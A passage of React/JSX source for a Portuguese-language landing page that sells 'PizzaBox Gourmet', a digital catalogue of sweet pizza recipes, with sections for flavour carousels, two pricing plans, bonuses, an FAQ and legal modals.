                <strong>
                  Foi pensando nisso que criamos o PizzaBox Gourmet — Seu Novo Campeão de Pedidos.
                </strong>
              </p>
              <p>
                Em vez de começar do zero, você terá mais de {pizzaboxOffer.recipeCount}{" "}
                possibilidades de sabores organizadas em fichas visuais de produção, para escolher
                os produtos que deseja preparar e montar seu próprio cardápio comercial.
              </p>
              <p>
                Você escolhe os sabores, segue as orientações e começa a construir sua própria
                produção de pizzas doces gourmet.
              </p>
            </div>
          </div>
        </section>

        {/* 03 — VITRINE COMERCIAL DO SEU CARDÁPIO */}
        <section className="section carousel-section">
          <div className="section-heading container">
            <p className="eyebrow">VITRINE COMERCIAL DO SEU CARDÁPIO</p>
            <h2>
              Mais de {pizzaboxOffer.recipeCount} sabores para transformar suas pizzas doces em
              verdadeiras tentações!
            </h2>
            <p>
              Descubra algumas das combinações gourmet que você poderá preparar com o PizzaBox
              Gourmet.
            </p>
          </div>

          <div className="pizzabox-vitrine-grid">
            {featuredPhotoFlavors.map((item) => (
              <figure className="pizzabox-photo-card" key={item.title}>
                <img
                  className="aspect-square!"
                  src={item.image}
                  alt={item.alt}
                  loading="lazy"
                  referrerPolicy="no-referrer"
                />
                <figcaption>{item.title}</figcaption>
                <p>{item.detail}</p>
              </figure>
            ))}
          </div>

          <div
            className="carousel-window pizzabox-sheets-carousel"
            tabIndex={0}
            aria-label="10 fichas de receitas reais do Módulo 01 do PizzaBox Gourmet"
          >
            <div className="recipe-track">
              {[...recipeSheetSamples, ...recipeSheetSamples].map((sheet, i) => (
                <figure
                  className="recipe-card pizzabox-sheet-card"
                  key={`${sheet.code}-${i}`}
                  aria-hidden={i >= recipeSheetSamples.length}
                >
                  <button
                    type="button"
                    className="pizzabox-sheet-trigger"
                    tabIndex={i >= recipeSheetSamples.length ? -1 : 0}
                    onClick={() => setActiveSheet(sheet)}
                    aria-label={`Ampliar ficha ${sheet.code}: ${sheet.title}`}
                  >
                    <img
                      src={sheet.image}
                      alt={
                        i >= recipeSheetSamples.length
                          ? ""
                          : `${sheet.code} — ${sheet.title} (PizzaBox Gourmet)`
                      }
                      loading="lazy"
                      referrerPolicy="no-referrer"
                    />
                    <figcaption>{sheet.title}</figcaption>
                    <p>{sheet.code} · Toque para ampliar</p>
                  </button>
                </figure>
              ))}
            </div>
          </div>

          <div className="carousel-summary">
            <strong>
              E esses são apenas 10 dos mais de {pizzaboxOffer.recipeCount} sabores que você
              encontrará no PizzaBox Gourmet!
            </strong>
            <p>
              Você ainda poderá explorar combinações clássicas, frutas, brigadeiros, chocolates
              premium, pistache, cremes especiais e sabores exclusivos para renovar seu cardápio.
            </p>
            <p>
              Crie pizzas individuais, pizzas tradicionais, minipizzas, combos de sobremesas e
              opções especiais para datas comemorativas.
            </p>
          </div>
          <div className="fichas-cta">
            <Button variant="purchase" size="purchase" onClick={showPlans}>
              QUERO ACESSAR OS +{pizzaboxOffer.recipeCount} SABORES
              <ArrowRight />
            </Button>
          </div>
        </section>

        {/* 04 — MÉTODO PIZZABOX MAGNÉTICO 4D */}
        <section className="section mechanism-section">
          <div className="container">
            <div className="section-heading">
              <p className="eyebrow">MÉTODO PIZZABOX MAGNÉTICO 4D</p>
              <h2>
                Esqueça os livros de receitas tradicionais. Conheça o Método PizzaBox Magnético 4D!
              </h2>
              <p>
                Um sistema que conecta escolha de sabores, produção, apresentação e comercialização.
              </p>
            </div>
            <div className="mechanism-grid">
              {mechanismSteps.map((m) => (
                <article className="mechanism-card" key={m.title}>
                  <span className="mechanism-step-label">{m.step}</span>
                  <h3>{m.title}</h3>
                  {m.lines.map((line) => (
                    <p key={line}>{line}</p>
                  ))}
                </article>
              ))}
            </div>
            <p className="mechanism-signature">ESCOLHA → PRODUZA → ENCANTE → VENDA</p>
            <div className="fichas-cta">
              <Button variant="purchase" size="purchase" onClick={showPlans}>
                QUERO COMEÇAR MEU PIZZABOX HOJE
                <ArrowRight />
              </Button>
            </div>
          </div>
        </section>

        {/* 05 — ORGANIZAÇÃO PASSO A PASSO */}
        <section className="section fichas-section">
          <div className="container">
            <div className="section-heading">
              <p className="eyebrow">ORGANIZAÇÃO PASSO A PASSO</p>
              <h2>Cada sabor acompanha sua própria ficha visual de produção!</h2>
              <p>Tudo organizado para você consultar durante a produção, sem complicações.</p>
            </div>
            <div className="fichas-grid-eight">
              {sheetElements.map(({ icon: Icon, title, text }) => (
                <article className="ficha-card" key={title}>
                  <span className="ficha-icon">
                    <Icon size={20} />
                  </span>
                  <h3>{title}</h3>
                  <p>{text}</p>
                </article>
              ))}
            </div>
          </div>
        </section>

        {/* 06 — OPORTUNIDADE COMERCIAL EM CASA */}
        <section className="section opportunity-section">
          <div className="container opportunity-grid">
            <div className="opportunity-media">
              <img
                src={kitchenOrdersImg}
                alt="Empreendedora caseira sorrindo na própria cozinha segurando pizza doce gourmet em caixa de presente com visor transparente e visualizando novo pedido pelo aplicativo de delivery"
                loading="lazy"
                referrerPolicy="no-referrer"
              />
            </div>
            <div className="target-content">
              <p className="eyebrow">OPORTUNIDADE COMERCIAL EM CASA</p>
              <h2>
                Sua cozinha pode ser o ponto de partida para uma nova fonte de renda — sem precisar
                de forno!
              </h2>
              <p className="deliverable-lead">
                Imagine ter um cardápio repleto de pizzas doces gourmet, com chocolates famosos,
                coberturas generosas e apresentações que despertam desejo antes mesmo da primeira
                mordida.
              </p>
              <p className="deliverable-lead">
                Você poderá oferecer seus produtos para amigos, familiares, vizinhos, clientes da
                sua região ou complementar o cardápio da sua pizzaria. Explore diferentes
                possibilidades de comercialização:
              </p>
              <ul className="opportunity-formats">
                {salesFormats.map((format) => (
                  <li key={format}>
                    <Check />
                    <span>{format}</span>
                  </li>
                ))}
              </ul>
              <p className="deliverable-lead">
                O PizzaBox Gourmet foi desenvolvido para ajudar você a organizar sua produção,
                ampliar suas possibilidades comerciais e destacar seu cardápio.
              </p>
              <div className="opportunity-cta">
                <Button variant="purchase" size="purchase" onClick={showPlans}>
                  QUERO TURBINAR O CARDÁPIO DA MINHA PIZZARIA
                  <ArrowRight />
                </Button>
              </div>
            </div>
          </div>
        </section>

        {/* 07 — PERFIL IDEAL */}
        <section className="section fichas-section">
          <div className="container pain-box">
            <p className="eyebrow">PERFIL IDEAL</p>
            <div className="section-heading">
              <h2>O PizzaBox Gourmet é para você que...</h2>
            </div>
            <ul className="social-proof-bullets target-audience-list">
              {targetAudience.map((item) => (
                <li key={item}>
                  <Check />
                  <span>{item}</span>
                </li>
              ))}
            </ul>
            <p className="deliverable-lead target-audience-note">
              Você não precisa ser um pizzaiolo profissional para começar a aprender. O material foi
              organizado para facilitar a consulta e a produção, inclusive para iniciantes.
            </p>
          </div>
        </section>

        {/* 08 — PRÉVIA DO SISTEMA */}
        <section className="section carousel-section">
          <div className="section-heading container">
            <p className="eyebrow">PRÉVIA DO SISTEMA</p>
            <h2>Veja como é o seu PizzaBox Gourmet por dentro!</h2>
            <p>
              Um catálogo visual, organizado e desenvolvido para facilitar sua rotina de produção.
            </p>
          </div>
          <div
            className="carousel-window pizzabox-system-carousel"
            tabIndex={0}
            aria-label="Prévia em carrossel das fichas de produção, cardápio e guia de organização do PizzaBox Gourmet"
          >
            <div className="recipe-track">
              {[...materialPreviews, ...materialPreviews].map((m, i) => (
                <article
                  className="pizzabox-system-card"
                  key={`${m.code}-${i}`}
                  aria-hidden={i >= materialPreviews.length}
                >
                  <button
                    type="button"
                    className="pizzabox-sheet-trigger"
                    tabIndex={i >= materialPreviews.length ? -1 : 0}
                    onClick={() => setActiveSheet({ code: m.code, title: m.title, image: m.image })}
                    aria-label={`Ampliar mockup ${m.code}: ${m.title}`}
                  >
                    <img
                      className="pizzabox-system-card-img"
                      src={m.image}
                      alt={
                        i >= materialPreviews.length
                          ? ""
                          : `Mockup ilustrativo — ${m.title} (${m.code})`
                      }
                      loading="lazy"
                      referrerPolicy="no-referrer"
                    />
                  </button>
                  <div className="ficha-sheet-header">
                    <span className="ficha-sheet-code">{m.code} · PIZZABOX GOURMET</span>
                    <strong>{m.title}</strong>
                  </div>
                  <div className="ficha-sheet-body">
                    <p>{m.detail}</p>
                  </div>
                  <div className="ficha-sheet-tags">
                    {m.tags.map((tag) => (
                      <span key={tag}>{tag}</span>
                    ))}
                  </div>
                </article>
              ))}
            </div>
          </div>
          <p className="example-note">
            Prévia ilustrativa da organização visual das fichas e dos materiais. Clique em qualquer
            mockup para ampliar.
          </p>
        </section>

        {/* 09 — CONTEÚDO COMPLETO DO ACESSO, 6 BÔNUS PRO E 4 FERRAMENTAS EXTRAS */}
        <section className="section deliverables-section">
          <div className="container">
            <div className="section-heading">
              <p className="eyebrow">CONTEÚDO COMPLETO DO ACESSO</p>
              <h2>Tudo o que você vai receber ao acessar o PizzaBox Gourmet</h2>
            </div>

            <div className="deliverable-main-card">
              <div className="deliverable-main-media">
                <img
                  src={heroMockupImg}
                  alt="Mockup premium do produto principal PizzaBox Gourmet — Seu Novo Campeão de Pedidos"
                  loading="lazy"
                  referrerPolicy="no-referrer"
                />
              </div>
              <div className="deliverable-main-info">
                <span className="deliverable-tag">INCLUÍDO NOS DOIS PLANOS</span>
                <h3>PIZZABOX GOURMET — Seu Novo Campeão de Pedidos</h3>
                <p className="deliverable-lead">
                  Um catálogo digital completo com mais de {pizzaboxOffer.recipeCount} combinações
                  de pizzas doces gourmet e fichas visuais de produção para ajudar você a montar seu
                  próprio cardápio comercial.
                </p>
                <ul className="deliverable-checklist">
                  {mainDeliverables.map((item) => (
                    <li key={item}>
                      <Check />
                      <span>{item}</span>
                    </li>
                  ))}
                </ul>
              </div>
            </div>

            <div className="deliverables-bonus-head">
              <span className="deliverable-tag bonus-tag">
                <Gift size={13} /> EXCLUSIVOS DO PIZZABOX GOURMET PRO (
                {pizzaboxOffer.complete.bonusCount} BÔNUS ESPECIAIS)
              </span>
              <h3>
                E para ajudar você a ir além da produção, preparei 6 bônus especiais para organizar,
                valorizar e divulgar seus produtos!
              </h3>
            </div>

            <div className="deliverables-grid">
              {bonusCards.map(({ icon: Icon, image, badge, title, text, benefits }) => (
                <article className="deliverable-card" key={badge}>
                  <button
                    type="button"
                    className="pizzabox-sheet-trigger"
                    onClick={() => setActiveSheet({ code: badge, title, image })}
                    aria-label={`Ampliar mockup do ${badge}: ${title}`}
                  >
                    <img
                      className="deliverable-mockup"
                      src={image}
                      alt={`Mockup ilustrativo do ${badge}: ${title}`}
                      loading="lazy"
                      referrerPolicy="no-referrer"
                    />
                  </button>
                  <div className="deliverable-card-top">
                    <span className="ficha-icon">
                      <Icon size={20} />
                    </span>
                    <span className="deliverable-badge">{badge}</span>
                  </div>
                  <h4>
                    {badge} — {title}
                  </h4>
                  <p>{text}</p>
                  <ul className="bonus-benefits">
                    {benefits.map((b) => (
                      <li key={b}>
                        <Check />
                        <span>{b}</span>
                      </li>
                    ))}
                  </ul>
                </article>
              ))}
            </div>

            <div className="deliverables-cta">
              <Button variant="purchase" size="purchase" onClick={showPlans}>
                QUERO O PIZZABOX GOURMET PRO
                <ArrowRight />
              </Button>
            </div>

            <div className="deliverables-extras-block deliverables-extras-spaced">
              <span className="deliverable-tag bonus-tag">
                <ListChecks size={13} /> 4 FERRAMENTAS EXTRAS DO PLANO PRO
              </span>
              <h3>Você ainda recebe 4 ferramentas para organizar sua produção!</h3>
              <div className="pizzabox-extras-grid">
                {extraTools.map((extra) => (
                  <div className="pizzabox-extra-item" key={extra.code}>
                    <Check size={18} />
                    <div>
                      <strong>
                        {extra.code} — {extra.title}
                      </strong>
                      <span>{extra.detail}</span>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </div>
        </section>

        {/* 10 — SEM BARREIRAS PARA COMEÇAR */}
        <section className="objection-band">
          <div className="container">
            <div className="objection-card">
              <p className="eyebrow">
                <Compass size={14} /> SEM BARREIRAS PARA COMEÇAR
              </p>
              <h2>Você não precisa ter uma grande pizzaria. Precisa começar com direção.</h2>
              <p>
                Muitas pessoas acreditam que precisam de uma pizzaria profissional, equipamentos
                caros ou dezenas de cursos para começar a produzir pizzas gourmet.
              </p>
              <p>
                Com o PizzaBox Gourmet, você poderá consultar os sabores disponíveis, escolher suas
                primeiras opções e organizar uma produção compatível com sua realidade.
              </p>
              <p>
                Comece testando pequenas quantidades, conheça seus custos, aperfeiçoe suas
                apresentações e aumente sua variedade conforme ganhar experiência.
              </p>
              <p>
                Se você já possui uma pizzaria, poderá utilizar o material para explorar novas
                opções de sobremesas, criar combos e renovar seu cardápio.
              </p>
            </div>
          </div>
        </section>

        {/* 11 — INSPIRAÇÕES DE APRESENTAÇÃO */}
        <section className="section social-proof-section">
          <div className="container">
            <div className="section-heading social-proof-heading">
              <p className="eyebrow">INSPIRAÇÕES DE APRESENTAÇÃO</p>
              <h2>Imagine suas próprias pizzas doces gourmet prontas para encantar clientes!</h2>
            </div>
            <div className="pizzabox-gallery-trio">
              {galleryPhotos.map((photo) => (
                <figure className="pizzabox-photo-card" key={photo.title}>
                  <img
                    src={photo.image}
                    alt={photo.title}
                    loading="lazy"
                    referrerPolicy="no-referrer"
                  />
                  <figcaption>{photo.title}</figcaption>
                  <p>{photo.detail}</p>
                </figure>
              ))}
            </div>
            <ul className="social-proof-bullets">
              {inspirationHighlights.map((item) => (
                <li key={item}>
                  <Check />
                  <span>{item}</span>
                </li>
              ))}
            </ul>
            <p className="example-note">
              Fotografias utilizadas como inspiração de apresentação e organização visual dos
              produtos.
            </p>
            <p className="mechanism-signature">ESCOLHA. PRODUZA. ENCANTE. VENDA.</p>
          </div>
        </section>

        {/* 12 — ESCOLHA SEU ACESSO / PLANOS */}
        <section className="section offer-section" ref={plansRef} id="planos">
          <div className="container">
            <div className="section-heading">
              <p className="eyebrow">ESCOLHA SEU ACESSO</p>
              <h2>
                Quanto custaria desenvolver mais de {pizzaboxOffer.recipeCount} sabores de pizzas
                doces por conta própria?
              </h2>
              <p>
                Pesquisar combinações, comprar chocolates para testes, desenvolver massas, organizar
                quantidades e montar um cardápio comercial pode exigir tempo e dedicação. Com o
                PizzaBox Gourmet, você terá um material organizado para consultar diferentes sabores
                e suas respectivas orientações de produção sempre que precisar — tudo através de um
                pagamento único, sem mensalidades.
              </p>
            </div>

            <div className="plans">
              <article className="plan">
                <span className="plan-badge">PLANO 01 — PIZZABOX ESSENCIAL</span>
                <h3>PIZZABOX ESSENCIAL</h3>
                <p className="plan-description">
                  Ideal para quem deseja começar a produzir pizzas doces gourmet e montar suas
                  primeiras opções de sabores.
                </p>
                <img
                  className="plan-image plan-image-wide"
                  src={heroMockupImg}
                  alt="Mockup do Plano 01 PizzaBox Essencial com +100 sabores de pizzas doces gourmet e fichas visuais de produção"
                  loading="lazy"
                  referrerPolicy="no-referrer"
                />
                <p className="plan-sublist-title">Você recebe:</p>
                <ul className="includes">
                  {essentialPlanItems.map((t) => (
                    <li key={t}>
                      <Check />
                      <span>{t}</span>
                    </li>
                  ))}
                </ul>
                <p className="plan-description">
                  Este plano não inclui os {pizzaboxOffer.complete.bonusCount} bônus especiais e as
                  4 ferramentas extras do PizzaBox Gourmet PRO.
                </p>
                <div className="price-area">
                  <p className="anchor">Pagamento único</p>
                  <p className="price">{formatPrice(pizzaboxOffer.basic.price)}</p>
                  <p className="price-sub">Acesso imediato • Material digital</p>
                  <Button variant="purchase" size="purchase" asChild>
                    <a href={pizzaboxOffer.checkout.basic}>
                      QUERO O PIZZABOX ESSENCIAL
                      <ArrowRight />
                    </a>
                  </Button>
                </div>
              </article>

              <article className="plan complete">
                <div className="plan-badges-row">
                  <span className="plan-badge">PLANO 02 — PIZZABOX GOURMET PRO</span>
                  <span className="plan-highlight-tag">MAIS COMPLETO • MELHOR CUSTO-BENEFÍCIO</span>
                </div>
                <h3>PIZZABOX GOURMET PRO</h3>
                <p className="plan-description">
                  Para quem deseja não apenas produzir pizzas doces gourmet, mas também organizar
                  seus custos, apresentação, cardápio, divulgação e delivery.
                </p>
                <img
                  className="plan-image plan-image-portrait"
                  src={proKitMockupImg}
                  alt="Mockup completo do Plano 02 PizzaBox Gourmet PRO com produto principal, seis bônus e quatro ferramentas extras"
                  loading="lazy"
                  referrerPolicy="no-referrer"
                />
                <p className="plan-sublist-title">Você recebe:</p>
                <ul className="includes">
                  {proPlanBaseItems.map((item, idx) => (
                    <li key={item}>
                      <Check />
                      <span>{idx === 0 ? <strong>{item}</strong> : item}</span>
                    </li>
                  ))}
                </ul>
                <p className="plan-sublist-title">+ 6 BÔNUS ESPECIAIS</p>
                <ul className="includes">
                  {proPlanBonusItems.map((item) => (
                    <li key={item}>
                      <Check />
                      <span>{item}</span>
                    </li>
                  ))}
                </ul>
                <p className="plan-sublist-title">+ 4 FERRAMENTAS EXTRAS</p>
                <ul className="includes">
                  {proPlanExtraItems.map((item) => (
                    <li key={item}>
                      <Check />
                      <span>{item}</span>
                    </li>
                  ))}
                </ul>
                <div className="price-area">
                  <p className="plan-upgrade-note">
                    Por apenas R$10,00 a mais, você recebe todos os{" "}
                    {pizzaboxOffer.complete.bonusCount} bônus especiais e as 4 ferramentas extras!
                  </p>
                  <p className="anchor">Pagamento único</p>
                  <p className="price">{formatPrice(pizzaboxOffer.complete.price)}</p>
                  <p className="price-sub">Acesso imediato • Pagamento único • Material digital</p>
                  <Button variant="purchase" size="purchase" asChild>
                    <a href={pizzaboxOffer.checkout.complete}>
                      QUERO O PIZZABOX GOURMET PRO
                      <ArrowRight />
                    </a>
                  </Button>
                </div>
              </article>
            </div>
            <p className="micro">
              <BookOpen size={13} /> Material 100% digital. Valores em reais brasileiros (BRL).
            </p>
          </div>
        </section>

        {/* 13 — ACESSO IMEDIATO */}
        <section className="section container">
          <div className="assurance">
            <div className="assurance-icon">
              <ShieldCheck aria-label="Entrega digital após confirmação" />
            </div>
            <p className="eyebrow">ACESSO IMEDIATO</p>
            <h2>Comece a acessar seu PizzaBox Gourmet após a confirmação do pagamento!</h2>
            <p>
              Todo o material é 100% digital e poderá ser acessado pelo celular, tablet ou
              computador. Após a confirmação da compra, você receberá as instruções de acesso
              conforme o sistema de entrega da plataforma. Não haverá envio de produtos físicos. O
              pagamento é único, sem cobranças recorrentes.
            </p>
          </div>
        </section>

        {/* 14 — PERGUNTAS FREQUENTES */}
        <section className="section faq-section container">
          <div className="section-heading">
            <p className="eyebrow">PERGUNTAS FREQUENTES</p>
            <h2>Tiramos as suas dúvidas</h2>
          </div>
          <Accordion type="single" collapsible className="faq-list">
            {faqs.map(([q, a], i) => (
              <AccordionItem value={`faq-${i}`} key={q}>
                <AccordionTrigger>{q}</AccordionTrigger>
                <AccordionContent>
                  <p>{a}</p>
                </AccordionContent>
              </AccordionItem>
            ))}
          </Accordion>
        </section>

        {/* 15 — CTA FINAL */}
        <section className="pause-band">
          <Heart />
          <h2>
            Seu próximo campeão de pedidos pode sair da sua própria cozinha, sem precisar de forno!
          </h2>
          <p>
            Você não precisa continuar oferecendo apenas os mesmos sabores de sempre. Com o{" "}
            <strong>PizzaBox Gourmet — Seu Novo Campeão de Pedidos</strong>, você terá mais de{" "}
            {pizzaboxOffer.recipeCount} possibilidades de pizzas doces gourmet para escolher,
            produzir e apresentar aos seus clientes. Transforme chocolates famosos em combinações
            irresistíveis, crie novas opções de sobremesas, monte combos diferenciados e dê o
            próximo passo para destacar seu delivery.
          </p>
          <div className="closing-badges">
            <span>+{pizzaboxOffer.recipeCount} SABORES GOURMET</span>
            <span>CHOCOLATES FAMOSOS</span>
            <span>FICHAS VISUAIS DE PRODUÇÃO</span>
          </div>
          <p className="closing-highlight">ESCOLHA. PRODUZA. ENCANTE. VENDA.</p>
          <Button variant="purchase" size="purchase" onClick={showPlans}>
            QUERO TURBINAR O CARDÁPIO DA MINHA PIZZARIA
            <ArrowRight />
          </Button>
          <p className="micro">
            Acesso imediato a partir de {formatPrice(pizzaboxOffer.basic.price)}. • Pagamento único
            • Material 100% digital.
          </p>
        </section>
      </main>

      {/* 16 — RODAPÉ */}
      <footer>
        <div className="container footer-inner">
          <Brand />
          <div>
            <div className="footer-legal-links">
              <button type="button" onClick={() => setLegalModal("termos")}>
                Termos de uso
              </button>
              <button type="button" onClick={() => setLegalModal("privacidade")}>
                Política de privacidade
              </button>
              <button type="button" onClick={() => setLegalModal("reembolso")}>
                Política de reembolso
              </button>
              <button type="button" onClick={() => setLegalModal("suporte")}>
                Contato e suporte
              </button>
            </div>
            <p>
              © 2026 — PizzaBox Gourmet — Seu Novo Campeão de Pedidos.
              <br />
              Este é um material educacional de produção artesanal e organização comercial. Os
              resultados de vendas e renda variam conforme dedicação, custos, qualidade dos
              produtos, divulgação e condições do mercado. Não existe garantia de faturamento ou
              lucro.
              <br />
              As marcas comerciais mencionadas pertencem aos seus respectivos titulares. Este
              material é independente e não possui afiliação, patrocínio ou parceria oficial com
              essas marcas.
            </p>
          </div>
        </div>
      </footer>

      {legalModal && (
        <div
          className="legal-modal-backdrop"
          role="dialog"
          aria-modal="true"
          aria-labelledby="legal-modal-title"
          onClick={() => setLegalModal(null)}
        >
          <div className="legal-modal" onClick={(e) => e.stopPropagation()}>
            <h3 id="legal-modal-title">{legalCopy[legalModal].title}</h3>
            <p>{legalCopy[legalModal].body}</p>
            <button type="button" className="legal-modal-close" onClick={() => setLegalModal(null)}>
              Fechar
            </button>
          </div>
        </div>
      )}

      {activeSheet && (
        <div
          className="legal-modal-backdrop"
          role="dialog"
          aria-modal="true"
          aria-labelledby="sheet-lightbox-title"
          onClick={() => setActiveSheet(null)}
        >
          <div className="pizzabox-sheet-lightbox" onClick={(e) => e.stopPropagation()}>
            <img
              src={activeSheet.image}
              alt={`${activeSheet.code} — ${activeSheet.title}`}
              referrerPolicy="no-referrer"
            />
            <div className="pizzabox-sheet-lightbox-bar">
              <strong id="sheet-lightbox-title">
                {activeSheet.code} — {activeSheet.title}
              </strong>
              <button
                type="button"
                className="legal-modal-close"
                onClick={() => setActiveSheet(null)}
              >
                Fechar
              </button>
            </div>
          </div>
        </div>
      )}

      {/* BOTÃO FIXO / STICKY */}
      <div className={`sticky-offer ${sticky ? "visible" : ""}`} inert={!sticky}>
        <div className="sticky-inner">
          <div className="sticky-price">
            PizzaBox Essencial<strong>{formatPrice(pizzaboxOffer.basic.price)}</strong>
          </div>
          <Button variant="purchase" size="purchase" onClick={showPlans}>
            QUERO O PIZZABOX — A PARTIR DE {formatPrice(pizzaboxOffer.basic.price)}
            <ArrowRight />
          </Button>
        </div>
      </div>
    </div>
  );
}
